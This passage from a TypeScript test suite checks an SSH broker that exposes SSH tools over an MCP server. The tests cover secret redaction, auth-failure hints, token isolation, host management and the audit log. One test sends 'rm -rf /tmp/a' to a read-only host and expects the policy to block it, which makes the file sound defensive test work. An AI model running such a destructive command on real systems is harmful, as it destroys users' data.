      "/bin/sh",
      [askpassPath, "deploy@example.com's password: "],
      { encoding: "utf8" },
    );
    expect(password).toBe("hunter2\n");
    plan.cleanup();
  });

  it("clears inherited askpass variables for jump hops without a secret", () => {
    const root = makeTempDir("t3-ssh-broker-plan-");
    const stateDir = NodePath.join(root, "state");
    const plan = createSshExecutionPlan({
      chain: [
        hostRecord({
          id: "bastion",
          host: "10.0.0.1",
          authType: "private-key",
          privateKey: "KEY-BASTION",
        }),
        hostRecord({ id: "target", host: "10.0.0.2", password: "target-password" }),
      ],
      remoteCommand: "uname -a",
      stateDir,
      sshBinary: "/usr/bin/ssh",
      tempRoot: root,
    });
    const bastionScript = plan.hops[0]?.scriptPath;
    if (bastionScript === undefined) throw new Error("expected a jump hop script");
    const script = NodeFS.readFileSync(bastionScript, "utf8");
    expect(script).toContain("exec env -u SSH_ASKPASS -u SSH_ASKPASS_REQUIRE");
    expect(script).not.toContain("SSH_ASKPASS=");
    expect(plan.hops[0]?.askpassPath).toBeUndefined();
    plan.cleanup();
  });
});

describe("ssh executor auth diagnostics", () => {
  const fakeSsh = (script: string): string => {
    const binary = NodePath.join(makeTempDir("t3-ssh-broker-bin-"), "fake-ssh");
    NodeFS.writeFileSync(binary, `#!/bin/sh\n${script}`, { mode: 0o755 });
    NodeFS.chmodSync(binary, 0o755);
    return binary;
  };

  it("appends a password hint on permission denied without leaking secrets", async () => {
    const stateDir = makeTempDir("t3-ssh-broker-state-");
    const binary = fakeSsh("echo 'deploy@10.0.0.5: Permission denied (password).' >&2\nexit 255\n");
    const executor = new SshExecutor({
      stateDir,
      sshBinary: binary,
      redactSecrets: () => ["hunter2"],
    });
    const result = await executor.execCommand([hostRecord({ password: "hunter2" })], "echo ok");
    expect(result.exitCode).toBe(255);
    expect(result.stderr).toContain(
      "[t3-ssh hint] Password authentication was rejected for deploy@10.0.0.5:22.",
    );
    expect(result.stderr).toContain("PermitRootLogin prohibit-password");
    expect(result.stderr).not.toContain("hunter2");
  });

  it("appends a public key hint through testConnection and skips other failures", async () => {
    const stateDir = makeTempDir("t3-ssh-broker-state-");
    const executor = new SshExecutor({
      stateDir,
      sshBinary: fakeSsh("echo 'Permission denied (publickey).' >&2\nexit 255\n"),
    });
    const chain = [
      hostRecord({
        authType: "private-key",
        privateKey: "-----BEGIN OPENSSH PRIVATE KEY-----\nAAAA\n-----END OPENSSH PRIVATE KEY-----",
      }),
    ];
    const result = await executor.testConnection(chain);
    expect(result.ok).toBe(false);
    expect(result.error).toContain(
      "[t3-ssh hint] Public key authentication was rejected for deploy@10.0.0.5:22.",
    );
    expect(result.error).toContain("authorized_keys");
    expect(result.error).not.toContain("PRIVATE KEY");

    const fileFailure = new SshExecutor({
      stateDir: makeTempDir("t3-ssh-broker-state-"),
      sshBinary: fakeSsh("echo 'cat: /srv/missing: No such file or directory' >&2\nexit 1\n"),
    });
    const thrown = await fileFailure.execCommand([hostRecord()], "echo ok");
    expect(thrown.stderr).toContain("No such file or directory");
    expect(thrown.stderr).not.toContain("[t3-ssh hint]");
  });

  it("expands home paths and truncates UTF-8 bytes before redacting", async () => {
    const stateDir = makeTempDir("t3-ssh-broker-state-");
    const capture = NodePath.join(makeTempDir("t3-ssh-broker-args-"), "args");
    const executor = new SshExecutor({
      stateDir,
      sshBinary: fakeSsh(`printf '%s\\n' "$@" > ${shellSingleQuote(capture)}\nprintf 'aébc'\n`),
      redactSecrets: () => ["supersecret"],
    });
    const chain = [hostRecord({ authType: "private-key", privateKey: "KEY-FOR-TEST" })];

    const short = await executor.readFile(chain, "~/notes", 2);
    expect(short.content).toBe("a");
    expect(NodeFS.readFileSync(capture, "utf8")).toContain(`"$HOME/"'notes'`);

    const redacting = new SshExecutor({
      stateDir,
      sshBinary: fakeSsh("printf 'xx supersecret yy'\n"),
      redactSecrets: () => ["supersecret"],
    });
    const result = await redacting.readFile([hostRecord()], "/tmp/notes", 20);
    expect(result.content).toContain("[REDACTED_SECRET]");
  });
});

interface HttpResult {
  readonly status: number;
  readonly json: unknown;
  readonly text: string;
}

function httpRequest(
  port: number,
  options: {
    readonly method: string;
    readonly path: string;
    readonly authorization?: string;
    readonly token?: string;
    readonly body?: unknown;
  },
): Promise<HttpResult> {
  const payload = options.body === undefined ? undefined : JSON.stringify(options.body);
  const headers: Record<string, string> = {};
  if (options.authorization !== undefined) headers.authorization = options.authorization;
  else if (options.token !== undefined) headers.authorization = "Bearer " + options.token;
  if (payload !== undefined) {
    headers["content-type"] = "application/json";
    headers["content-length"] = String(Buffer.byteLength(payload));
  }
  return new Promise<HttpResult>((resolve, reject) => {
    const request = NodeHttp.request(
      { host: "127.0.0.1", port, path: options.path, method: options.method, headers },
      (response) => {
        const chunks: Buffer[] = [];
        response.on("data", (chunk: Buffer) => chunks.push(chunk));
        response.on("end", () => {
          const text = Buffer.concat(chunks).toString("utf8");
          let json: unknown;
          try {
            json = text === "" ? undefined : (JSON.parse(text) as unknown);
          } catch {
            json = undefined;
          }
          resolve({ status: response.statusCode ?? 0, json, text });
        });
      },
    );
    request.on("error", reject);
    if (payload !== undefined) request.write(payload);
    request.end();
  });
}

const asRecord = (value: unknown): Record<string, unknown> => {
  if (typeof value !== "object" || value === null || Array.isArray(value)) {
    throw new Error("expected a JSON object");
  }
  return value as Record<string, unknown>;
};

const asArray = (value: unknown): unknown[] => {
  if (!Array.isArray(value)) throw new Error("expected a JSON array");
  return value;
};

const asString = (value: unknown): string => {
  if (typeof value !== "string") throw new Error("expected a JSON string");
  return value;
};

const toolText = (result: HttpResult): string => {
  const response = asRecord(result.json);
  const payload = asRecord(response.result);
  const content = asArray(payload.content);
  return asString(asRecord(content[0]).text);
};

interface RunningBroker {
  readonly server: NodeHttp.Server;
  readonly port: number;
}

async function startBroker(store: SshBrokerStore, executor?: SshExecutor): Promise<RunningBroker> {
  const { server } = createBrokerServer(executor === undefined ? { store } : { store, executor });
  await new Promise<void>((resolve) => server.listen(0, "127.0.0.1", resolve));
  const address = server.address();
  if (address === null || typeof address === "string") throw new Error("expected a TCP listener");
  return { server, port: address.port };
}

async function stopBroker(broker: RunningBroker): Promise<void> {
  broker.server.closeAllConnections();
  await new Promise<void>((resolve) => broker.server.close(() => resolve()));
}

describe("broker HTTP server", () => {
  it("isolates MCP and admin tokens", async () => {
    const store = new SshBrokerStore({ stateDir: makeTempDir("t3-ssh-broker-http-") });
    store.upsertHost({
      id: "web",
      host: "10.0.0.5",
      username: "deploy",
      password: "deploy-password",
      permissionMode: "read-only",
    });
    const broker = await startBroker(store);
    const tokens = store.getTokens();
    try {
      const initialize = await httpRequest(broker.port, {
        method: "POST",
        path: "/mcp",
        token: tokens.mcpToken,
        body: { jsonrpc: "2.0", id: 1, method: "initialize", params: {} },
      });
      expect(initialize.status).toBe(200);
      expect(asRecord(initialize.json)).toMatchObject({
        jsonrpc: "2.0",
        id: 1,
        result: {
          protocolVersion: "2025-03-26",
          capabilities: { tools: {} },
          serverInfo: { name: "t3-ssh-broker", version: "1.0.0" },
        },
      });

      const initialized = await httpRequest(broker.port, {
        method: "POST",
        path: "/mcp",
        token: tokens.mcpToken,
        body: { jsonrpc: "2.0", method: "notifications/initialized" },
      });
      expect(initialized.status).toBe(202);

      const empty = await httpRequest(broker.port, {
        method: "POST",
        path: "/mcp",
        token: tokens.mcpToken,
      });
      expect(empty.status).toBe(400);
      expect(asRecord(asRecord(empty.json).error).code).toBe(-32700);

      const lowercaseBearer = await httpRequest(broker.port, {
        method: "POST",
        path: "/mcp",
        authorization: "bearer " + tokens.mcpToken,
        body: { jsonrpc: "2.0", id: 8, method: "ping" },
      });
      expect(lowercaseBearer.status).toBe(200);

      const ping = await httpRequest(broker.port, {
        method: "POST",
        path: "/mcp",
        token: tokens.mcpToken,
        body: { jsonrpc: "2.0", id: 2, method: "ping" },
      });
      expect(ping.status).toBe(200);
      expect(asRecord(ping.json).result).toEqual({});

      const tools = await httpRequest(broker.port, {
        method: "POST",
        path: "/mcp",
        token: tokens.mcpToken,
        body: { jsonrpc: "2.0", id: 3, method: "tools/list" },
      });
      const toolNames = asArray(asRecord(asRecord(tools.json).result).tools).map((tool) =>
        asString(asRecord(tool).name),
      );
      expect(toolNames).toEqual(["ssh_list_hosts", "ssh_exec", "ssh_read_file", "ssh_write_file"]);

      const listHosts = await httpRequest(broker.port, {
        method: "POST",
        path: "/mcp",
        token: tokens.mcpToken,
        body: {
          jsonrpc: "2.0",
          id: 4,
          method: "tools/call",
          params: { name: "ssh_list_hosts", arguments: {} },
        },
      });
      expect(listHosts.status).toBe(200);
      expect(toolText(listHosts)).toContain('"web"');
      expect(toolText(listHosts)).not.toContain("10.0.0.5");

      const blocked = await httpRequest(broker.port, {
        method: "POST",
        path: "/mcp",
        token: tokens.mcpToken,
        body: {
          jsonrpc: "2.0",
          id: 5,
          method: "tools/call",
          params: { name: "ssh_exec", arguments: { host: "web", command: "rm -rf /tmp/a" } },
        },
      });
      expect(blocked.status).toBe(200);
      expect(asRecord(asRecord(blocked.json).result).isError).toBe(true);
      expect(toolText(blocked)).toContain("Blocked by policy");

      const writeBlocked = await httpRequest(broker.port, {
        method: "POST",
        path: "/mcp",
        token: tokens.mcpToken,
        body: {
          jsonrpc: "2.0",
          id: 6,
          method: "tools/call",
          params: {
            name: "ssh_write_file",
            arguments: { host: "web", path: "/tmp/a", content: "x" },
          },
        },
      });
      expect(asRecord(asRecord(writeBlocked.json).result).isError).toBe(true);

      const audit = await httpRequest(broker.port, {
        method: "GET",
        path: "/admin/audit?limit=20",
        token: tokens.adminToken,
      });
      expect(audit.status).toBe(200);
      const entries = asArray(asRecord(audit.json).entries).map((entry) => asRecord(entry));
      expect(entries.some((entry) => entry.action === "ssh_exec" && entry.allowed === false)).toBe(
        true,
      );
      expect(JSON.stringify(entries)).not.toContain("deploy-password");

      const mcpOnAdmin = await httpRequest(broker.port, {
        method: "GET",
        path: "/admin/hosts",
        token: tokens.mcpToken,
      });
      expect(mcpOnAdmin.status).toBe(403);

      const adminOnMcp = await httpRequest(broker.port, {
        method: "POST",
        path: "/mcp",
        token: tokens.adminToken,
        body: { jsonrpc: "2.0", id: 7, method: "ping" },
      });
      expect(adminOnMcp.status).toBe(401);

      const anonymous = await httpRequest(broker.port, { method: "GET", path: "/admin/health" });
      expect(anonymous.status).toBe(401);

      const health = await httpRequest(broker.port, {
        method: "GET",
        path: "/admin/health",
        token: tokens.adminToken,
      });
      expect(health.status).toBe(200);
      expect(asRecord(health.json)).toMatchObject({ ok: true, hostCount: 1, version: "1.0.0" });
    } finally {
      await stopBroker(broker);
    }
  });

  it("surfaces the remote error when a read fails", async () => {
    const store = new SshBrokerStore({ stateDir: makeTempDir("t3-ssh-broker-http-") });
    store.upsertHost({
      id: "web",
      host: "10.0.0.5",
      username: "deploy",
      password: "deploy-password",
      permissionMode: "read-only",
    });
    const sshBinary = NodePath.join(makeTempDir("t3-ssh-broker-bin-"), "fake-ssh");
    NodeFS.writeFileSync(
      sshBinary,
      "#!/bin/sh\necho 'cat: /srv/missing: No such file or directory' >&2\nexit 1\n",
      {
        mode: 0o755,
      },
    );
    const previousBinary = process.env.T3_SSH_BIN;
    process.env.T3_SSH_BIN = sshBinary;
    const broker = await startBroker(store);
    try {
      const read = await httpRequest(broker.port, {
        method: "POST",
        path: "/mcp",
        token: store.getTokens().mcpToken,
        body: {
          jsonrpc: "2.0",
          id: 1,
          method: "tools/call",
          params: { name: "ssh_read_file", arguments: { host: "web", path: "/srv/missing" } },
        },
      });
      const result = asRecord(asRecord(read.json).result);
      expect(result.isError).toBe(true);
      expect(toolText(read)).toContain("No such file or directory");
      expect(toolText(read)).not.toContain("ssh exited with code");

      const audit = await httpRequest(broker.port, {
        method: "GET",
        path: "/admin/audit?limit=10",
        token: store.getTokens().adminToken,
      });
      const entries = asArray(asRecord(audit.json).entries).map((entry) => asRecord(entry));
      const readEntry = entries.find((entry) => entry.action === "ssh_read_file");
      expect(readEntry?.allowed).toBe(true);
      expect(readEntry?.exitCode).toBe(1);
    } finally {
      await stopBroker(broker);
      if (previousBinary === undefined) delete process.env.T3_SSH_BIN;
      else process.env.T3_SSH_BIN = previousBinary;
    }
  });

  it("serves admin host CRUD and audit queries", async () => {
    const store = new SshBrokerStore({ stateDir: makeTempDir("t3-ssh-broker-http-") });
    const broker = await startBroker(store);
    const tokens = store.getTokens();
    try {
      const created = await httpRequest(broker.port, {
        method: "POST",
        path: "/admin/hosts",
        token: tokens.adminToken,
        body: {
          id: "api",
          label: "API",
          host: "10.0.0.9",
          username: "deploy",
          password: "api-password",
          permissionMode: "standard",
        },
      });
      expect(created.status).toBe(201);
      const createdHost = asRecord(asRecord(created.json).host);
      expect(createdHost.id).toBe("api");
      expect(createdHost.hasPassword).toBe(true);
      expect(createdHost).not.toHaveProperty("password");
      expect(JSON.stringify(createdHost)).not.toContain("api-password");

      const listed = await httpRequest(broker.port, {
        method: "GET",
        path: "/admin/hosts",
        token: tokens.adminToken,
      });
      expect(asArray(asRecord(listed.json).hosts)).toHaveLength(1);

      const updated = await httpRequest(broker.port, {
        method: "PUT",
        path: "/admin/hosts/api",
        token: tokens.adminToken,
        body: { label: "API v2", host: "10.0.0.10", username: "deploy" },
      });
      expect(updated.status).toBe(200);
      expect(asRecord(asRecord(updated.json).host).label).toBe("API v2");
      expect(store.getHost("api")?.password).toBe("api-password");

      const missing = await httpRequest(broker.port, {
        method: "PUT",
        path: "/admin/hosts/missing",
        token: tokens.adminToken,
        body: { label: "Nope", host: "10.0.0.11", username: "deploy" },
      });
      expect(missing.status).toBe(404);

      const bastion = await httpRequest(broker.port, {
        method: "POST",
        path: "/admin/hosts",
        token: tokens.adminToken,
        body: { id: "bastion", host: "10.0.0.1", username: "jump", password: "jump-password" },
      });
      expect(bastion.status).toBe(201);
      const app = await httpRequest(broker.port, {
        method: "POST",
        path: "/admin/hosts",
        token: tokens.adminToken,
        body: {
          id: "app",
          host: "10.0.0.2",
          username: "deploy",
          password: "app-password",
          jumpHostId: "bastion",
        },
      });
      expect(app.status).toBe(201);

      const referenced = await httpRequest(broker.port, {
        method: "DELETE",
        path: "/admin/hosts/bastion",
        token: tokens.adminToken,
      });
      expect(referenced.status).toBe(409);

      const removed = await httpRequest(broker.port, {
        method: "DELETE",
        path: "/admin/hosts/app",
        token: tokens.adminToken,
      });
      expect(removed.status).toBe(200);
      expect(asRecord(removed.json)).toEqual({ deleted: true });

      const invalid = await httpRequest(broker.port, {
        method: "POST",
        path: "/admin/hosts",
        token: tokens.adminToken,
        body: { id: "bad host", host: "10.0.0.2", username: "deploy" },
      });
      expect(invalid.status).toBe(400);

      const audit = await httpRequest(broker.port, {
        method: "GET",
        path: "/admin/audit?limit=50",
        token: tokens.adminToken,
      });
      expect(audit.status).toBe(200);
      const actions = asArray(asRecord(audit.json).entries).map((entry) => asRecord(entry).action);
      expect(actions).toContain("admin.host.create");
      expect(actions).toContain("admin.host.delete");
    } finally {
      await stopBroker(broker);
    }
  });

  it("tests a draft host without persisting it and audits the attempt", async () => {
    const stateDir = makeTempDir("t3-ssh-broker-http-");
    const store = new SshBrokerStore({ stateDir });
    store.upsertHost({
      id: "web",
      host: "10.0.0.5",
      username: "deploy",
      password: "stored-password",
    });
    const hostsFile = NodePath.join(stateDir, "hosts.enc");
    const persisted = NodeFS.readFileSync(hostsFile, "utf8");
    const tokens = store.getTokens();
    const okBroker = await startBroker(
      store,
      new SshExecutor({
        stateDir,
        sshBinary: writeFakeSsh("echo 'ok'; echo 'draft-host'\n"),
      }),
    );
    try {
      const draft = await httpRequest(okBroker.port, {
        method: "POST",
        path: "/admin/hosts/test",
        token: tokens.adminToken,
        body: {
          id: "draft",
          label: "Draft",
          host: "10.0.0.7",
          username: "deploy",
          password: "draft-password",
        },
      });
      expect(draft.status).toBe(200);
      expect(asRecord(draft.json)).toMatchObject({ ok: true, banner: "draft-host" });

      const edited = await httpRequest(okBroker.port, {
        method: "POST",
        path: "/admin/hosts/test",
        token: tokens.adminToken,
        body: { id: "web", host: "10.0.0.9", username: "deploy" },
      });
      expect(edited.status).toBe(200);
      expect(asRecord(edited.json).ok).toBe(true);

      expect(store.getHost("draft")).toBeUndefined();
      expect(store.getHost("web")?.host).toBe("10.0.0.5");
      expect(store.getHost("web")?.password).toBe("stored-password");
      expect(NodeFS.readFileSync(hostsFile, "utf8")).toBe(persisted);

      const audit = await httpRequest(okBroker.port, {
        method: "GET",
        path: "/admin/audit?limit=50",
        token: tokens.adminToken,
      });
      const entries = asArray(asRecord(audit.json).entries).map((entry) => asRecord(entry));
      expect(
        entries.some(
          (entry) =>
            entry.action === "admin.host.test-draft" &&
            entry.hostId === "draft" &&
            entry.allowed === true,
        ),
      ).toBe(true);
    } finally {
      await stopBroker(okBroker);
    }

    const failingBroker = await startBroker(
      store,
      new SshExecutor({
        stateDir,
        sshBinary: writeFakeSsh(
          "echo 'deploy@10.0.0.5: Permission denied (password).' >&2\nexit 255\n",
        ),
      }),
    );
    try {
      const failed = await httpRequest(failingBroker.port, {
        method: "POST",
        path: "/admin/hosts/test",
        token: tokens.adminToken,
        body: { id: "web", host: "10.0.0.5", username: "deploy" },
      });
      expect(failed.status).toBe(200);
      const payload = asRecord(failed.json);
      expect(payload.ok).toBe(false);
      expect(asString(payload.error)).toContain("Permission denied");
    } finally {
      await stopBroker(failingBroker);
    }
  });
});
